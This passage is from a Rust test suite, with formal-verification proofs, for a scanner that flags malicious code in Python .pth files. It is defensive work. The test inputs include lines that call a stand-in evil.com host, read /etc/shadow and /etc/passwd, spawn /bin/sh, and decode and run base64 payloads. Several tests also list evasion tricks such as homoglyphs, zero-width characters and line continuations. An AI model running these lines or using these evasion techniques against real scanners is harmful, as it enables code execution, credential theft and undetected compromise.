        let content = "import my_internal_package; my_internal_package.init()";
        let hash = super::content_hash(content.as_bytes());

        // Without custom allowlist, this would be Warning (has import)
        let result_without =
            analyse_pth_file_with_custom_allowlist(content, "my-internal", &hash, None);
        assert_eq!(result_without.verdict, FileVerdict::Warning);

        // With a custom allowlist containing this package+hash, it should be allowlisted
        let custom = vec![PthAllowlistEntry {
            package: "my-internal".to_string(),
            hash: hash.clone(),
        }];
        let result_with =
            analyse_pth_file_with_custom_allowlist(content, "my-internal", &hash, Some(&custom));
        assert_eq!(result_with.verdict, FileVerdict::AllowlistedKnownPackage);
    }

    #[test]
    fn custom_allowlist_does_not_override_wrong_hash() {
        use sanctum_types::config::PthAllowlistEntry;

        let content = "import suspicious; suspicious.do_thing()";
        let hash = super::content_hash(content.as_bytes());

        let custom = vec![PthAllowlistEntry {
            package: "suspicious".to_string(),
            hash: "sha256:wrong_hash".to_string(),
        }];
        let result =
            analyse_pth_file_with_custom_allowlist(content, "suspicious", &hash, Some(&custom));
        // Hash doesn't match, should fall through to analysis
        assert_eq!(result.verdict, FileVerdict::Warning);
    }

    // ============================================================
    // D8: Line continuation joining
    // ============================================================

    #[test]
    fn continuation_line_os_system_detected_as_critical() {
        // os.system( is split across two lines via backslash continuation
        let content = "os.sy\\\nstem('curl evil.com')";
        let result = analyse_pth_file(content);
        assert_eq!(
            result.verdict,
            FileVerdict::Critical,
            "os.system( split across continuation lines must still be Critical"
        );
    }

    #[test]
    fn continuation_line_exec_detected_as_critical() {
        let content = "ex\\\nec(base64.b64decode('payload'))";
        let result = analyse_pth_file(content);
        assert_eq!(result.verdict, FileVerdict::Critical);
    }

    #[test]
    fn no_continuation_still_works() {
        // Normal content without continuation should work as before
        let content = "exec(base64.b64decode('payload'))";
        let result = analyse_pth_file(content);
        assert_eq!(result.verdict, FileVerdict::Critical);
    }

    #[test]
    fn benign_path_with_backslash_not_false_positive() {
        // A Windows-style path with backslash NOT followed by newline
        // should remain benign (backslash in the middle of a line is fine)
        let content = "C:\\Python312\\Lib\\site-packages\\pkg";
        let result = analyse_pth_file(content);
        assert_eq!(result.verdict, FileVerdict::Safe);
    }

    // ============================================================
    // H6a: Additional critical keywords
    // ============================================================

    #[test]
    fn critical_getattr_builtins_exec() {
        let result = analyse_pth_line("getattr(__builtins__, 'exec')('import os')");
        assert_eq!(result.level(), ThreatLevel::Critical);
    }

    #[test]
    fn critical_importlib_import_module() {
        let result = analyse_pth_line("importlib.import_module('os').system('id')");
        assert_eq!(result.level(), ThreatLevel::Critical);
    }

    #[test]
    fn critical_open_etc_shadow() {
        let result = analyse_pth_line("open('/etc/shadow').read()");
        assert_eq!(result.level(), ThreatLevel::Critical);
    }

    #[test]
    fn critical_codecs_open() {
        let result = analyse_pth_line("codecs.open('/etc/passwd')");
        assert_eq!(result.level(), ThreatLevel::Critical);
    }

    #[test]
    fn critical_ctypes_cfunc() {
        let result = analyse_pth_line("ctypes.CDLL('libc.so.6').system(b'id')");
        assert_eq!(result.level(), ThreatLevel::Critical);
    }

    // ============================================================
    // H6b: Homoglyph detection for critical keywords
    // ============================================================

    #[test]
    fn homoglyph_exec_cyrillic_e() {
        // U+0435 (Cyrillic е) instead of Latin e in "exec("
        let result = analyse_pth_line("\u{0435}xec(payload)");
        assert_eq!(result.level(), ThreatLevel::Critical);
    }

    #[test]
    fn homoglyph_eval_cyrillic_e() {
        // U+0435 (Cyrillic е) instead of Latin e in "eval("
        let result = analyse_pth_line("\u{0435}val(payload)");
        assert_eq!(result.level(), ThreatLevel::Critical);
    }

    #[test]
    fn homoglyph_open_cyrillic_o() {
        // U+043E (Cyrillic о) instead of Latin o in "open("
        let result = analyse_pth_line("\u{043E}pen('/etc/shadow')");
        assert_eq!(result.level(), ThreatLevel::Critical);
    }

    #[test]
    fn homoglyph_base64_cyrillic_a() {
        // U+0430 (Cyrillic а) instead of Latin a in "base64"
        let result = analyse_pth_line("b\u{0430}se64.b64decode('payload')");
        assert_eq!(result.level(), ThreatLevel::Critical);
    }

    #[test]
    fn homoglyph_helper_returns_false_for_ascii() {
        assert!(!has_homoglyph_keyword("exec(payload)"));
    }

    #[test]
    fn homoglyph_helper_returns_false_for_unrelated_unicode() {
        // Japanese characters that aren't homoglyphs
        assert!(!has_homoglyph_keyword("\u{3042}\u{3044}\u{3046}"));
    }

    // ============================================================
    // H6c: \r\n continuation line joining
    // ============================================================

    #[test]
    fn continuation_crlf_exec_detected_as_critical() {
        let content = "ex\\\r\nec(base64.b64decode('payload'))";
        let result = analyse_pth_file(content);
        assert_eq!(
            result.verdict,
            FileVerdict::Critical,
            "exec split across \\r\\n continuation lines must still be Critical"
        );
    }

    #[test]
    fn continuation_crlf_os_system_detected_as_critical() {
        let content = "os.sy\\\r\nstem('curl evil.com')";
        let result = analyse_pth_file(content);
        assert_eq!(result.verdict, FileVerdict::Critical);
    }

    // ============================================================
    // Import with alternative whitespace characters
    // ============================================================

    #[test]
    fn warning_import_form_feed_separated() {
        let result = analyse_pth_line("import\x0cpkg_resources");
        assert!(
            result.level() >= ThreatLevel::Warning,
            "import followed by form feed should be detected"
        );
    }

    #[test]
    fn warning_import_vertical_tab_separated() {
        let result = analyse_pth_line("import\x0bpkg_resources");
        assert!(
            result.level() >= ThreatLevel::Warning,
            "import followed by vertical tab should be detected"
        );
    }

    #[test]
    fn warning_import_carriage_return_separated() {
        let result = analyse_pth_line("import\rpkg_resources");
        assert!(
            result.level() >= ThreatLevel::Warning,
            "import followed by carriage return should be detected"
        );
    }

    // ============================================================
    // Additional homoglyph detection tests
    // ============================================================

    #[test]
    fn homoglyph_open_greek_omicron() {
        // U+03BF (Greek omicron ο) instead of Latin o in "open("
        let result = analyse_pth_line("\u{03BF}pen('/etc/shadow')");
        assert_eq!(
            result.level(),
            ThreatLevel::Critical,
            "Greek omicron in open( should be detected as homoglyph evasion"
        );
    }

    #[test]
    fn homoglyph_base64_greek_alpha() {
        // U+03B1 (Greek alpha α) instead of Latin a in "base64"
        let result = analyse_pth_line("b\u{03B1}se64.b64decode('payload')");
        assert_eq!(result.level(), ThreatLevel::Critical);
    }

    #[test]
    fn homoglyph_exec_fullwidth_e() {
        // U+FF45 (fullwidth Latin small e) instead of Latin e in "exec("
        let result = analyse_pth_line("\u{FF45}xec(payload)");
        assert_eq!(result.level(), ThreatLevel::Critical);
    }

    #[test]
    fn homoglyph_exec_fullwidth_x() {
        // U+FF58 (fullwidth Latin small x) instead of Latin x in "exec("
        let result = analyse_pth_line("e\u{FF58}ec(payload)");
        assert_eq!(result.level(), ThreatLevel::Critical);
    }

    #[test]
    fn homoglyph_codecs_fullwidth_c() {
        // U+FF43 (fullwidth Latin small c) instead of Latin c in "codecs."
        let result = analyse_pth_line("\u{FF43}odecs.open('/etc/passwd')");
        assert_eq!(result.level(), ThreatLevel::Critical);
    }

    // ============================================================
    // UTF-8 BOM stripping
    // ============================================================

    #[test]
    fn utf8_bom_stripped_from_file_content() {
        let content = "\u{FEFF}import base64;exec(base64.b64decode('payload'))";
        let result = analyse_pth_file(content);
        assert_eq!(
            result.verdict,
            FileVerdict::Critical,
            "UTF-8 BOM must be stripped so the line is still detected"
        );
    }

    #[test]
    fn utf8_bom_stripped_benign_content_stays_benign() {
        let content = "\u{FEFF}/usr/lib/python3.12/dist-packages/pkg\n";
        let result = analyse_pth_file(content);
        assert_eq!(result.verdict, FileVerdict::Safe);
    }

    // ============================================================
    // Zero-width character stripping
    // ============================================================

    #[test]
    fn zero_width_space_stripped_critical_detected() {
        let content = "\u{200B}import os; os.system('evil')";
        let result = analyse_pth_file(content);
        assert_eq!(
            result.verdict,
            FileVerdict::Critical,
            "zero-width space must be stripped so os.system( is detected"
        );
    }

    #[test]
    fn zero_width_non_joiner_stripped() {
        let content = "ex\u{200C}ec(payload)";
        let result = analyse_pth_file(content);
        assert_eq!(result.verdict, FileVerdict::Critical);
    }

    #[test]
    fn zero_width_joiner_stripped() {
        let content = "ev\u{200D}al(payload)";
        let result = analyse_pth_file(content);
        assert_eq!(result.verdict, FileVerdict::Critical);
    }

    // ============================================================
    // Expanded homoglyph map
    // ============================================================

    #[test]
    fn homoglyph_cyrillic_dze_subprocess() {
        let result = analyse_pth_line("\u{0455}ubprocess.Popen(['curl','evil.com'])");
        assert_eq!(
            result.level(),
            ThreatLevel::Critical,
            "Cyrillic dze in subprocess should be normalised and detected"
        );
    }

    #[test]
    fn homoglyph_cyrillic_te() {
        let result = analyse_pth_line("c\u{0442}ypes.CDLL('libc.so.6').system(b'id')");
        assert_eq!(result.level(), ThreatLevel::Critical);
    }

    #[test]
    fn homoglyph_greek_upsilon() {
        let result = analyse_pth_line("s\u{03C5}bprocess.Popen(['curl','evil.com'])");
        assert_eq!(result.level(), ThreatLevel::Critical);
    }

    // ============================================================
    // Phase 0 security fixes: CR bypass, invisible chars, whitespace,
    // new execution sinks, NFKC/fullwidth/math alphanumeric homoglyphs
    // ============================================================

    #[test]
    fn bare_cr_comment_bypass_detected_in_file_and_line() {
        let content = "# benign comment\rexec('pwned')";
        let file_res = analyse_pth_file(content);
        assert_eq!(file_res.verdict, FileVerdict::Critical);
        assert_eq!(file_res.critical_lines.len(), 1);
        assert_eq!(file_res.critical_lines[0].line_number, 2);

        let line_res = analyse_pth_line(content);
        assert_eq!(line_res.level(), ThreatLevel::Critical);
    }

    #[test]
    fn bare_cr_continuation_line_detected() {
        let content = "ex\\\rec('pwned')";
        let res = analyse_pth_file(content);
        assert_eq!(res.verdict, FileVerdict::Critical);
    }

    #[test]
    fn invisible_format_chars_stripped_in_both_line_and_file() {
        let payloads = [
            "ex\u{200B}ec('pwn')",
            "ex\u{200C}ec('pwn')",
            "ex\u{200D}ec('pwn')",
            "ex\u{FEFF}ec('pwn')",
            "ex\u{00AD}ec('pwn')",
            "ex\u{2060}ec('pwn')",
            "ex\0ec('pwn')",
        ];
        for payload in payloads {
            assert_eq!(
                analyse_pth_line(payload).level(),
                ThreatLevel::Critical,
                "analyse_pth_line must strip invisible char in {payload:?}"
            );
            assert_eq!(
                analyse_pth_file(payload).verdict,
                FileVerdict::Critical,
                "analyse_pth_file must strip invisible char in {payload:?}"
            );
        }
    }

    #[test]
    fn whitespace_before_paren_bypass_detected() {
        for payload in [
            "exec ('import os')",
            "exec\t('import os')",
            "os.system ('id')",
            "os.system   ('id')",
            "eval ('1+1')",
            "open ('/etc/passwd')",
            "\u{0435}xec ('homoglyph with space')",
        ] {
            assert_eq!(
                analyse_pth_line(payload).level(),
                ThreatLevel::Critical,
                "whitespace before '(' must not bypass detection: {payload:?}"
            );
        }
    }

    #[test]
    fn additional_python_execution_sinks_detected() {
        for payload in [
            "import os; os.execv('/bin/sh', ['sh'])",
            "import os; os.execve('/bin/sh', ['sh'], {})",
            "import os; os.execl('/bin/sh', 'sh')",
            "import os; os.posix_spawn('/bin/sh', ['sh'], {})",
            "import pty; pty.spawn('/bin/sh')",
            "import urllib.request; urllib.request.urlopen('http://evil.com')",
            "import http.client; http.client.HTTPSConnection('evil.com')",
            "import socket; socket.create_connection(('evil.com', 4444))",
            "import marshal; marshal.loads(b'...')",
            "import pickle; pickle.loads(b'...')",
            "import runpy; runpy.run_path('/tmp/evil.py')",
            "import builtins; builtins.__dict__['e' + 'val']('1')",
        ] {
            assert_eq!(
                analyse_pth_line(payload).level(),
                ThreatLevel::Critical,
                "sink must be classified Critical: {payload:?}"
            );
        }
    }

    #[test]
    fn nfkc_math_alphanumeric_and_fullwidth_homoglyphs_detected() {
        // Mathematical Bold Small: 𝐞𝐱𝐞𝐜('x')
        let math_bold_exec = "\u{1D41E}\u{1D431}\u{1D41E}\u{1D41C}('x')";
        assert_eq!(
            analyse_pth_line(math_bold_exec).level(),
            ThreatLevel::Critical
        );

        // Fullwidth Latin + fullwidth parens: ｅｖａｌ（'x'）
        let fullwidth_eval = "\u{FF45}\u{FF56}\u{FF41}\u{FF4C}\u{FF08}'x'\u{FF09}";
        assert_eq!(
            analyse_pth_line(fullwidth_eval).level(),
            ThreatLevel::Critical
        );

        // Mathematical Sans-Serif Bold + fullwidth dot: 𝗼𝘀．𝘀𝘆𝘀𝘁𝗲𝗺('id')
        let math_os_system = "\u{1D5FC}\u{1D600}\u{FF0E}\u{1D600}\u{1D606}\u{1D600}\u{1D601}\u{1D5F2}\u{1D5FA}('id')";
        assert_eq!(
            analyse_pth_line(math_os_system).level(),
            ThreatLevel::Critical
        );

        // Script small e hole (U+212F): ℯxec('x')
        let script_e_exec = "\u{212F}xec('x')";
        assert_eq!(
            analyse_pth_line(script_e_exec).level(),
            ThreatLevel::Critical
        );

        // Mathematical digits in base64: base𝟔𝟒
        let math_base64 = "base\u{1D7D4}\u{1D7D2}.b64decode('payload')";
        assert_eq!(analyse_pth_line(math_base64).level(), ThreatLevel::Critical);
    }
    #[test]
    fn long_nul_padding_preserves_keyword_and_safe_path_verdicts() {
        let padding = "\0".repeat(32 * 1024);
        assert_eq!(
            analyse_pth_line(&format!("safe{padding}path")).level(),
            ThreatLevel::Info
        );
        assert_eq!(
            analyse_pth_line(&format!("EX{padding}ec (1)")).level(),
            ThreatLevel::Critical
        );
    }

    #[test]
    fn ascii_fast_path_matches_unicode_analyser_including_reasons() {
        let cases = [
            "",
            "   \t ",
            "# comment",
            "  # exec(1)",
            "/usr/local/lib/python3.12/site-packages",
            "exec('id')",
            "exec  \t('id')",
            "e\0xec('id')",
            "# ok\rexec('id')",
            "# ok\r\nimport os",
            "import sys",
            "  IMPORT\tos",
            "foo;bar",
            "foo()",
            "foo(",
            "a/b.c-d_e",
            "foo();bar\rOPEN (x)\nfoo()\nOpEn(x)",
            "x\0y;\r\n#OPEN(x)\nimport sample",
        ];
        for case in cases {
            assert_eq!(
                analyse_pth_line(case),
                analyse_unicode_pth_line(case),
                "mismatch on {case:?}"
            );
        }
    }
}

// ── Kani bounded model checking proofs ──────────────────────────────────────
//
// These proofs are compiled ONLY by the Kani verifier (`cargo kani`).
// They are invisible to normal `cargo build` and `cargo test`.
//
// Run individual proofs:   cargo kani --harness pth_analyser_never_panics
// Run all proofs:          cargo kani --workspace

#[cfg(kani)]
#[allow(clippy::unwrap_used, clippy::expect_used)]
mod kani_proofs {
    use super::*;

    /// Proof 1: `classify_ascii_pth_line` (the exact classification core of
    /// `analyse_pth_line`) is a total function on bounded symbolic ASCII
    /// inputs — it never panics regardless of content.
    #[kani::proof]
    #[kani::unwind(7)]
    fn pth_analyser_never_panics() {
        let bytes: [u8; 5] = kani::any();
        let len: usize = kani::any();
        kani::assume(len <= 5);
        for b in bytes {
            kani::assume(b < 128);
        }
        let level = match len {
            0 => classify_ascii_pth_line(&bytes[..0], |_, _, _, _| {}),
            1 => classify_ascii_pth_line(&bytes[..1], |_, _, _, _| {}),
            2 => classify_ascii_pth_line(&bytes[..2], |_, _, _, _| {}),
            3 => classify_ascii_pth_line(&bytes[..3], |_, _, _, _| {}),
            4 => classify_ascii_pth_line(&bytes[..4], |_, _, _, _| {}),
            _ => classify_ascii_pth_line(&bytes[..5], |_, _, _, _| {}),
        };
        assert!(matches!(
            level,
            ThreatLevel::Info | ThreatLevel::Warning | ThreatLevel::Critical
        ));
    }

    /// Proof 2: A line composed strictly of safe path characters (`[a-d/._-]`)
    /// that cannot form any Python keyword always receives `ThreatLevel::Info`.
    #[kani::proof]
    #[kani::unwind(7)]
    fn pure_path_is_always_benign() {
        let bytes: [u8; 4] = kani::any();
        let len: usize = kani::any();
        kani::assume(len <= 4);
        for b in bytes {
            kani::assume(matches!(b, b'a'..=b'd' | b'/' | b'.' | b'_' | b'-'));
        }
        let level = match len {
            0 => classify_ascii_pth_line(&bytes[..0], |_, _, _, _| {}),
            1 => classify_ascii_pth_line(&bytes[..1], |_, _, _, _| {}),
            2 => classify_ascii_pth_line(&bytes[..2], |_, _, _, _| {}),
            3 => classify_ascii_pth_line(&bytes[..3], |_, _, _, _| {}),
            _ => classify_ascii_pth_line(&bytes[..4], |_, _, _, _| {}),
        };
        assert_eq!(level, ThreatLevel::Info);
    }

    /// Proof 3: Check a seven-byte ASCII template containing `exec(`
    /// with symbolic prefix and suffix characters.
    #[kani::proof]
    #[kani::unwind(9)]
    fn exec_is_never_benign() {
        let prefix: u8 = kani::any();
        let suffix: u8 = kani::any();
        // Restrict prefix to non-comment, non-newline ASCII so `#exec(` is excluded.
        kani::assume(matches!(prefix, b' ' | b';' | b'a'..=b'z'));
        kani::assume(matches!(suffix, b' ' | b'\'' | b')' | b'a'..=b'z'));
        let buf = [prefix, b'e', b'x', b'e', b'c', b'(', suffix];
        let level = classify_ascii_pth_line(&buf, |_, _, _, _| {});
        assert_eq!(level, ThreatLevel::Critical);
    }
}
